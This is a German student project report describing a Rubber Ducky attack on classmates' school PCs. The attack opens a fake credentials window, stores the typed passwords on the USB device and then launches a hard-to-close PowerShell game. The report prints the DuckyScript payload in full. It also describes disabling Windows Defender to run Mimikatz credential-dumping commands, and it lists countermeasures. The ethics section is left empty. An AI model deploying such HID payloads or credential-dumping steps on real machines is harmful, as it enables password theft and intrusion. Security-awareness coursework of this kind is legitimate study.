Gruppen Mitglieder: Petra Bernroitner, Lisa Hintermaier, Sarah Krottenhammer          
Fach: ITSE5- Übungen        
Datum: 09.11.2026, 16.11.2026, 26.11.2026, 27.11.2026         

---

# Bericht PhishnGame

## Darstellung der Idee (Angriffsart, Zielgruppe, Bezug zu realen Angriffen)

### Unsere ursprüngliche Idee:
Bei der Benuteranmeldung am Schul-PC wird mittels RubberDucky der Benutzer und das Passwort abgefangen. Dann melden wir uns als Angreifer bei dem abgefangenen Benutzer an und spielen per Powershell ein Spiel ein, dass bei der nächsten Anmeldung des Victims für einige Minuten ausgeführt wird. Dieser kann das Spiel dann erst nach dem Gewinn wieder verlassen.           
Aufgrund gewisser Probleme (genauer beschrieben in der Umsetzung) mussten wir unsere Idee ändern.
### Endgültige Idee:
Da wir bei der Anmeldung die Benutzerdaten nicht abfragen können aufgrund von Secure Sign-In, fragen wir diese erst nach der Anmeldung ab. Dazu wird ein Credentials-Fenster geöffnet, wo im Angriffsfall der User seine Anmeldedaten eingibt. Diese werden dann in einem Textfile auf dem RubberDucky gespeichert. Bestätigt das Victim die Eingabe im Credentials-Fenster, wird vom RubberDucky ein Zahlenrate-Spiel ausgeführt, welches das Victim bis zum Erraten einer Zufallszahl nicht mehr verlassen kann. Der RubberDucky wird dabei in einen USB-Port des Schul-PCs gesteckt.      
Gleichzeitig können 2 Schüler:innen angegriffen werden, da 2 RubberDuckys zur Verfügung stehen.         

### Angriffsart:           
Es handelt sich um einen Social -Engineering-Angriff in Kombination mit einem HID-basierten Angriff (HID = Human Interface Device).
Es handelt sich um Social Engineering, da die Opfer durch ein Credentials-Fenster dazu verleitet werden, ihre persönlichen Anmeldedaten freiwillig einzugeben. Dabei wird das Vertrauen der Benutzer ausgenutzt, um an vertrauliche Informationen zu gelangen.
Außerdem handelt sich um einen HID-basierten Angriff, da der Rubber Ducky vom Computer als gewöhnliche USB-Tastatur erkannt wird. Dadurch kann er automatisiert Tastatureingaben ausführen und Befehle auf dem Schul-PC auslösen.          
                  
### Zielgruppe:           
Schüler:innen der 4AHITS            

### Bezug zu realen Angriffen          
Unsere Idee ähnelt mehreren realen Angriffsmethoden:         
1) Manipulierte USB-Geräte, die sich als Tastatur ausgeben und dadurch Befehle auf einem fremden Computer ausführen.    
2) Credential Phishing: Durch gefälschte Anmeldefenster werden Benutzer dazu verleitet, ihre Zugangsdaten preiszugeben.    
3) Ransomware / Screen Locker: Das Zahlenrate-Spiel ähnelt Screen-Locker-Angriffen, bei welchen der Zugriff auf den Computer durch eine Bildschirmsperre eingeschränkt wird. Im Gegensatz zu klassischer Ransomware wird bei unserer Idee kein Lösegeld gefordert.       

### Real ausgeführter, ähnlicher Angriff:
FIN7 – BadUSB-Angriff
Die Cyberkriminelle Gruppe FIN7 verschickte USB-Sticks an Unternehmen in den USA. Die Sendungen enthielten gefälschte Geschenkkarten und sollten die Empfänger dazu verleiten, die USB-Sticks an ihre Computer anzuschließen.
Nach dem Anschließen erkannte der Computer das Gerät als Tastatur. Der USB-Stick führte daraufhin automatisch Tastatureingaben aus, um Schadsoftware auf dem Computer auszuführen.       

---

## Ethischer Rahmen (Freigabe, eigene Regeln, Aufklärung der Betroffenen)


---

## Umsetzung: 
### Architektur des Systems: 

#### Code von Spiel - Lisa: 
  
``` ssh 
REM 5 Minuten warten (5 * 60 * 1000 = 300000 ms)
DELAY 300000

GUI r
DELAY 800
STRING powershell -NoExit -WindowStyle Maximized
ENTER
DELAY 1500

STRING $code = @'
ENTER
STRING $timeoutSeconds = 300
ENTER
STRING $startTime = Get-Date
ENTER
STRING $secret = Get-Random -Minimum 1 -Maximum 101
ENTER
STRING $versuche = 0
ENTER
STRING $gewonnen = $false
ENTER
STRING Clear-Host
ENTER
STRING Write-Host "=== Zahlenraten (1-100) ===" -ForegroundColor Cyan
ENTER
STRING Write-Host "Du hast maximal 5 Minuten. Viel Erfolg!" -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING while (((Get-Date) - $startTime).TotalSeconds -lt $timeoutSeconds) {
ENTER
STRING     $rest = [math]::Round($timeoutSeconds - ((Get-Date) - $startTime).TotalSeconds)
ENTER
STRING     Write-Host "Verbleibende Zeit: $rest Sekunden" -ForegroundColor DarkGray
ENTER
STRING     $eingabe = Read-Host "Dein Tipp"
ENTER
STRING     if ([string]::IsNullOrWhiteSpace($eingabe)) { continue }
ENTER
STRING     if ($eingabe -match '^\d+$') {
ENTER
STRING         $zahl = [int]$eingabe
ENTER
STRING         $versuche++
ENTER
STRING         if ($zahl -eq $secret) {
ENTER
STRING             Write-Host ""
ENTER
STRING             Write-Host "Richtig! Die Zahl war $secret." -ForegroundColor Green
ENTER
STRING             Write-Host "Du hast $versuche Versuch(e) gebraucht." -ForegroundColor Green
ENTER
STRING             $gewonnen = $true
ENTER
STRING             break
ENTER
STRING         }
ENTER
STRING         elseif ($zahl -lt $secret) { Write-Host "Zu niedrig!" -ForegroundColor Yellow }
ENTER
STRING         else { Write-Host "Zu hoch!" -ForegroundColor Yellow }
ENTER
STRING     }
ENTER
STRING     else { Write-Host "Bitte nur eine Zahl eingeben." -ForegroundColor Red }
ENTER
STRING }
ENTER
STRING Clear-Host
ENTER
STRING if ($gewonnen) {
ENTER
STRING     Write-Host "Spiel beendet - du hast gewonnen!" -ForegroundColor Green
ENTER
STRING } else {
ENTER
STRING     Write-Host "Zeit abgelaufen! Die gesuchte Zahl war $secret." -ForegroundColor Red
ENTER
STRING }
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host "  AUFKLAERUNG / WICHTIGER HINWEIS" -ForegroundColor Red
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Dieses Spiel wurde ueber einen USB-Stick gestartet." -ForegroundColor Yellow
ENTER
STRING Write-Host "Schaut IMMER nach, welche USB-Sticks am PC stecken!" -ForegroundColor Yellow
ENTER
STRING Write-Host "Unbekannte USB-Sticke koennen gefaehrlich sein." -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Druecke eine Taste zum Beenden..."
ENTER
STRING $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
ENTER
STRING '@
ENTER
DELAY 500
STRING $code | Out-File -FilePath "$env:TEMP\spiel.ps1" -Encoding utf8
ENTER
DELAY 700
STRING powershell -ExecutionPolicy Bypass -WindowStyle Maximized -File "$env:TEMP\spiel.ps1"
ENTER
```

### Erklärung zu dem Spiel: 
Es ist ein einfaches Zahlenraten-Spiel in der PowerShell:

Der Computer denkt sich eine geheime Zahl zwischen 1 und 100 aus.
Der Spieler hat 5 Minuten Zeit, die Zahl zu erraten.
Bei jedem Tipp bekommt man die Rückmeldung „Zu niedrig!“ oder „Zu hoch!“.
Wenn die richtige Zahl erraten wird → Gewinn-Meldung.
Wenn die Zeit abläuft → die gesuchte Zahl wird angezeigt.

Danach erscheint die Aufklärungs-Meldung:             
Dieses Spiel wurde über einen Rubber Ducky gestartet.       
Das Spiel schließt sich bewusst nicht automatisch, nachdem die Zahl erraten wurde oder die Zeit abgelaufen ist. Stattdessen bleibt das maximierte Fenster offen und lässt sich nicht einfach „wegklicken“. Damit bauen wir eine zweite Challenge ein: Die Schüler müssen selbst erkennen, dass im Hintergrund ein Prozess läuft, und diesen gezielt über den Task-Manager beenden.

Zum Schluss habe ich noch einen Timer eingebaut, damit man den Rubber Ducky einstecken kann, bevor der Schüler: inn den Raum betritt, damit die Schüler nichts davon mitbekommen. 



KI Aufwand: Zuerst haben wir Ideen gesammelt, welche Spiele man einbauen kann und welche Spiele auch lustig für die Schüler sind. Dannach habe ich versucht ein Grundkonzept für das Spiel aufzubauen. Die Grund Ansätze des Spieles haben funktioniert, jedoch habe ich es in C geschrieben und  habe dann mit der KI (Crock) darüber gearbeitet, dass man es auf den Rubber Ducky spielen kann und dann auch auf der PowerShell ausführen kann. 

---

### Mimikatz im Proof-of-Concept zu Windows-Anmeldedaten - Petra 

### Was ist Mimikatz?
Mimikatz ist ein Open-Source-Tool mit dem man eine Windows Sicherheitslücke zeigen kann: Windows speichert Anmeldeinformationen (Passwörter, Hashes, Kerberos-Tickets) teilweise im Klartext im Arbeitsspeicher des Prozesses lsass.exe (Local Security Authority Subsystem Service). Mimikatz liest diesen Speicher aus und macht die dort liegenden Daten sichtbar.
 
Mimikatz ist heutzutage ein Standardwerkzeug in Penetrationstests, wird aber auch von Angreifern missbraucht. 
Es ist kein Virus, es verbreitet sich nicht selbst, installiert keine Hintertüren und greift nicht auf das Netzwerk zu. 
Es liest nur den lokalen Speicher des Rechners aus, auf dem es ausgeführt wird.

**Kernfunktion für unseren PoC:**
 
```privilege::debug``` – verschafft dem Tool Debug-Rechte (Voraussetzung für den Speicherzugriff).
```sekurlsa::logonpasswords``` – liest Anmeldedaten (Benutzername, Domäne, NTLM-Hash, teils Klartextpasswort) aus dem LSASS-Speicher.
 
### Versuch
 
Ursprünglich war der Plan, Mimikatz auf einem Rubber Ducky auszuführen, nachdem man sich auf dem Rechner angemeldet hat.
 
1. Mimikatz von der offiziellen GitHub-Seite heruntergeladen und entpacken.     (https://github.com/gentilkiwi/mimikatz/releases)      
![](https://github.com/user-attachments/assets/89b5aa22-8e5f-4275-aeb5-5ba2e71a44af)        

2. Windows Defender erkannte das Tool sofort als „HackTool" und blockierte Download.
3. Windows Defender und den Browser SmartScreen ausschalten
4. zusätzlich Ordnerausschluss in den Defender-Einstellungen (da darf was "bösartiges" liegen)
5. Ausführung von Mimikatz.exe als Administrator auf dem Schulrechner (da konnte man sich Admin Rechte geben) 
### Testbefehle:     
```privilege::debug``` -> erfolgreich (Antwort = Privilege '20' OK).         

![](https://github.com/user-attachments/assets/1882a785-0155-44e7-bd56-9d7ad3c2dd41)       

``sekurlsa::logonpasswords``` -> schlug fehl (Antwort =  ERROR kuhl_m_sekurlsa_acquireLSA)  

![](https://github.com/user-attachments/assets/d9b1f980-c421-4839-b456-7f5774bca897)        


- Der Fehler *acquireLSA* bedeutet, dass Windows den Zugriff auf den LSASS-Speicher verweigert. 
- Ursache: LSA-Schutz (RunAsPPL) -> ab Windows 11 bei Neuinstallationen standardmäßig aktiv 
- kennzeichnet *lsass.exe* als geschützten Prozess, sogar mit Administratorrechte kann man den Speicher nicht auslesen
- es kann Credential Guard aktiv sein ->  Anmeldeinformationen werden in einer virtualisierten Umgebung isoliert und Auslesen von Klartextpasswörter vollständig verhindert

 
 
```lsadump::sam``` -> teilweise (Antwort = Domain und Syskey + Zugriff verweigert)
 
Es versucht lokale Benutzer-Hashes direkt aus der SAM-Datenbank der Festplatte zu lesen      
![](https://github.com/user-attachments/assets/2db09093-cf7f-4dde-a052-6a1be5ce9617)      


Syskey wird verwendet, um den Boot Key der SAM-Datenbank und andere Systemgeheimnisse zu schützen. 
*SAM = Security Account Manager (Sicherheitskonten-Manager)* -> lokale Benutzerkontodatenbank von Windows

 
**SAM entschlüsseln?**
 
Um lokale Benutzer-Hashes aus der SAM zu entschlüsseln, benötigt man:
 
- Die SAM-Registrierungsdatei (die verschlüsselten Hashes)
- Den Boot Key
Wenn man wie hier nur den "Syskey" hat, aber keine SYSTEM-Registrierungsdatei oder keinen extrahierten Boot Key, kann man (leider) die SAM nicht enschlüsseln.
 
Ein Wechsel auf ältere Mimikatz-Versionen (2.1.1, 2.2.1) brachte keine Änderung.
 
### Endergebnis
*Der Angriff ist an den Sicherheitsmechanismen von Windows 11 gescheitert.*
Dieser Versuch zeigt nicht, dass Mimikatz nicht funktioniert, sondern dass die Sicherheitsmechanismen von Windows 11 stärker sind und es gute Gegenmaßnahmen gegen *Credential Dumping* (Anmeldeinformationsdiebstahl) gibt. Die mehrschichtigen Schutzmechanismen (LSA Protection, Credential Guard, Defender-Signaturen) haben den Versuch abgewehrt bzw. blockiert.
 
*Die KI Deepseek hat bei allgemeinen Fragen geholfen wie z.B. "Was macht Mimikatz" und bei der Suche von bestimmten Befehlen. 
Anhand der Information wurden die Texte selbst geschrieben.*

---

## Durchführung:

Die zwei Rubber Duckys die wir präperiert haben stecken wir in der Stunde bevor die 4 AHITS kommt in zwei ausgewählte PCs. Bis der Timer abgelaufen ist können die Schüler und Schülerinnen ganz normal am PC arbeiten, und merken gar nichts davon. Wenn dann die 20 Minuten abgelaufen sind, öffnet sich das Ausführen-Fenster (Win+R) und die PowerShell wird geöffnet und der Code wird automatisch eingespielt. Während der Code eingespielt wird kann nichts mehr anklicken. Dannach erscheint das Eingabe Feld für die Benutzerdaten. Nachdem der Schüler dann Benutzername und Passwort eingegeben hat wird das Spiel gestartet, auch dieses Spiel kann man nicht mehr wegklicken, man muss es per Taskmanager stoppen. Die Benutzerdaten können wir dann über den Rubber Ducky einsehen. 

---

## Zusammenfassung der Ergebnisse: 

---


## Gegenmaßnahmen: Woran erkennt man den Angriff, wie schützt man sich? 

1) Unbekannter USB-Stick am PC –  Vor dem Anmelden kurz prüfen, was in den USB-Ports steckt. Zudem keine fremden USB-Sticks einstecken, die davor nicht geprüft werden. 
2) Tastatur „tippt von selbst“ – beim unserem Angriff öffnet sich plötzlich das Ausführen-Fenster (Win+R), PowerShell startet, Text erscheint ohne das man etwas tun muss.       
3) Unerwartetes Anmelde-/Credentials-Fenster – ein echtes Windows fragt nach der Anmeldung  nicht nochmal nach Benutzername und Passwort. So ein Fenster mitten in der Sitzung ist verdächtig. Zudem lässt sich das Fenster nicht einfach schließen, das deutet auf bösartigen code hin.           

---


## Reflexion: Was würdet ihr anders machen?
Das Projekt hat uns gezeigt, wie stark moderne Sicherheitsmechanismen sind – und das war gleichzeitig unsere größte Hürde. Unsere ursprüngliche Idee, die Anmeldedaten direkt beim Login abzufangen, ließ sich wegen Secure Sign-In nicht umsetzen. Beim nächsten Mal würden wir die Sicherheitskonfiguration der Ziel-PCs früher testen, bevor wir ein Konzept festlegen. So hätten wir uns die Planungsarbeit an einer Idee gespart, die technisch von Anfang an nicht funktionieren konnte, und von Beginn an auf die umgesetzte Variante mit dem Credentials-Fenster gesetzt.               
 
Ähnlich war es beim Mimikatz-Versuch: Der Angriff ist an LSA Protection, Credential Guard und dem Windows Defender gescheitert. Das war kein Fehler von uns, sondern ein Zeichen dafür, dass Windows 11 gut abgesichert ist. Trotzdem würden wir im Nachhinein schon vorab prüfen, ob RunAsPPL und Credential Guard aktiv sind, um den Aufwand  einschätzen zu können. Interessant wäre gewesen, den Versuch zusätzlich auf einem älteren oder bewusst unsicher konfigurierten Testsystem durchzuführen, um den Unterschied zwischen geschützten und ungeschützten Rechnern direkt zu zeigen.               

Beim Spiel selbst hat uns vor allem die Entwicklung Zeit gekostet, weil wir es zuerst in C aufgebaut und erst später auf PowerShell bzw. den Rubber Ducky umgestellt haben. Hätten wir von Anfang an in PowerShell gearbeitet, wäre der Weg kürzer gewesen.                

---

### Aufgabenverteilung:
Petra Bernroitner: Mimikatz         
Lisa Hintermaier: Entwicklung des Spiel + Anpassungen mit Sarah, damit das Spiel mit dem Abfangen der Daten zusammenhängt    
Sarah Krottenhammer: 
